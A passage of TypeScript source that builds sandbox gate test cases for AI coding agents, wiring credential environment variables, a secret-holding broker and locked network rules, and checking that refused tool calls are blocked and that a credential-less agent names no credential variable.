      commentCommands: REFUSAL_PROBE.commands,
      // And for one whose change request links are not collected.
      changeRequestCommands: REFUSAL_PROBE.changeRequestCommands,
      reportCreatedChangeRequests: true,
      maxTurns: null,
      agentEnv: [
        ...(compiled.env.length > 0
          ? [{ name: 'AGENTDESK_CREDENTIAL_ENV', value: compiled.env.map((e) => e.name).join(',') }]
          : []),
        // A sign-in file is written again only when its version changes.
        ...(compiled.secretEnv.length > 0 ? [{ name: 'AGENT_CREDENTIAL_VERSION', value: 'gate-1' }] : []),
        ...runtime.launchEnv({ model: gateCase.run.model ?? '', baseUrl, effort: null, credentialType: type }),
      ],
      deadlineSeconds: SETUP_SECONDS,
      resume: phase === 'resume',
      ...(phase === 'resume' ? { resumeNote: resumeTurn.run } : {}),
      botName: 'agentdesk',
      botEmail: 'agentdesk@example.test',
      author: { name: AUTHORIZED_BY, email: `${AUTHORIZED_BY}@example.test`, authorizedBy: AUTHORIZED_BY },
      setupTimeoutSeconds: SETUP_SECONDS,
      setupScript: null,
      pod: POD,
      broker: {
        placeholderEnv: [...compiled.env.filter((e) => e.name !== envKey), ...compiled.vars],
        hosts: grantHosts(compiled.routes),
        allowCidrs: ALLOW_CIDRS,
      },
    };
    const job = buildRunJob(o.locked ? { ...input, locked: { allowCidrs: ALLOW_CIDRS.join(',') } } : input);
    const args = dockerEnv(job, secret, id);
    // The endpoint guard's own test seam: fake custom hosts resolve to loopback, which it rightly refuses.
    args.push('-e', `AGENTDESK_GUARD_RESOLVE=${JSON.stringify({ '*': ['93.184.216.34'] })}`);
    const dir = join('cases', id, phase);
    await writePod(join(o.stateDir, dir), args, secret);
    if (o.locked) {
      await writeGateway(join(o.stateDir, dir), {
        job,
        secret,
        id,
        access: { level: 'limited', allowedRules: lockedRules, allowPackageManagers: false },
        always: [
          ...alwaysReachable([{ partKey: 'agent', access, via: 'broker' }], noRepo),
          { host: GATE_REPO.host, port: 443, paths: ['/**'], via: 'direct' },
        ],
      });
    }
    built.push({ id, phase: o.locked ? `locked-${phase}` : phase, dir });
  }

  const evidence: NonNullable<CaseMeta['evidence']> = {
    sign_in_and_turn: { where: 'start', text: signIn.expect },
    tool_call: { where: 'requests', text: toolCall.expect },
    resume_turn: { where: 'resume', text: resumeTurn.expect },
    ...(plugin_install ? { plugin_install: { where: 'start' as const, text: plugin_install.expect } } : {}),
    // A refused call shows in what the CLI sends the model next: the hook's reason, and no file.
    ...(commands.refused_call
      ? { refused_call: { where: 'requests' as const, text: commands.refused_call.expect } }
      : {}),
    ...(commands.refused_call_not_run
      ? { refused_call_not_run: { where: 'requests' as const, text: commands.refused_call_not_run.expect } }
      : {}),
    ...(commands.visible_comment_call
      ? { visible_comment_call: { where: 'requests' as const, text: commands.visible_comment_call.expect } }
      : {}),
    ...(commands.refused_create
      ? { refused_create: { where: 'requests' as const, text: commands.refused_create.expect } }
      : {}),
    ...(commands.refused_create_not_run
      ? { refused_create_not_run: { where: 'requests' as const, text: commands.refused_create_not_run.expect } }
      : {}),
    // The hook's report goes to the pod's log, not to the model.
    ...(commands.reported_create
      ? { reported_create: { where: 'start' as const, text: commands.reported_create.expect } }
      : {}),
    // The broker answers a refresh itself, so its own log is the proof.
    ...(commands.refresh_answered ? { refresh_answered: { where: 'answered' as const, text: '' } } : {}),
  };
  const [first, ...rest] = grants;
  if (first === undefined) throw new Error(`${id}: no phase was built`);
  const meta: CaseMeta = {
    id,
    plugin: o.plugin,
    caseName: gateCase.name,
    commands: Object.keys(evidence),
    expectedRefusals: gateCase.expectedRefusals ?? [],
    evidence,
    ...(o.locked ? { locked: 'limited' as const } : {}),
  };
  await writeCase(join(o.stateDir, 'cases', id), meta, [first, ...rest]);
  return built;
}

export interface BuildEmptyAgentCaseInput {
  plugin: string;
  gateCase: EmptyGateCase;
  pkg: AgentPackage;
  stateDir: string;
}

const CREDENTIAL_TYPES: AgentCredentialType[] = ['api_key', 'oauth_token', 'auth_json'];

/**
 * An agent with no credential: the worker compiles no agent part, so there is no pod to run. What can go wrong is the
 * agent's own launch env naming a credential variable, or the config that reads one.
 */
export async function buildEmptyAgentCase(o: BuildEmptyAgentCaseInput): Promise<BuiltCase> {
  const { gateCase } = o;
  const id = `${o.plugin}--${gateCase.name}`;
  const runtime = o.pkg.create(deps(gateCase.config));
  const env = runtime.launchEnv({
    model: gateCase.run.model ?? '',
    baseUrl: gateCase.run.baseUrl ?? null,
    effort: null,
    credentialType: null,
  });
  const keys = CREDENTIAL_TYPES.map((type) => runtime.credentialEnv(type)).filter((k) => k !== null);
  const named = env.find((e) => keys.some((k) => e.name === k || e.value.includes(k)));
  if (named) throw new Error(`${id}: with no credential the pod env names one in ${named.name}`);

  const compiled = compileGrant({ parts: [], run: { repoPath: null, ticketRef: null, boardPath: null } });
  const stored = await writeGrant({ compiled, subject: 'run', stateDir: o.stateDir });
  const dir = join('cases', id);
  const out = join(o.stateDir, dir);
  const args = env.flatMap((e) => ['-e', `${e.name}=${e.value}`]);
  await writePod(out, args, stored.secret);
  await writeCase(
    out,
    { id, plugin: o.plugin, caseName: gateCase.name, commands: [], expectedRefusals: [], evidence: {} },
    [stored.grant],
  );
  return { id, phase: 'none', dir };
}
